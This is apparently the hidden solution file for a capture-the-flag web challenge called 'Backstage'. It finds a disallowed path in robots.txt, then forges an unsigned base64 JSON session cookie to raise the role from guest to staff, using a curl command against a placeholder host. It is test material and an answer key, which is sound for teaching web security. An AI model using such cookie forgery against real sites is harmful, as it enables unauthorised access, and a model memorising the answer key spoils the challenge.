# Backstage: solution (do not include in the upload)

1. `GET /robots.txt` shows `Disallow: /backstage-7f3a`.
2. `GET /backstage-7f3a` returns 403: "Staff only. Your role is guest."
3. The `session` cookie set by `/` is base64 JSON: `{"user": "visitor", "role": "guest"}`.
4. Change `role` to `staff`, base64-encode it, and send it back:

   ```
   curl -s http://HOST:PORT/backstage-7f3a \
     -H "Cookie: session=$(printf '{"user": "visitor", "role": "staff"}' | base64 -w0)"
   ```
5. The page prints your personal flag, `VIT{...}` (48 hex characters). Each participant's flag is
   different, so submit the one from your own instance.
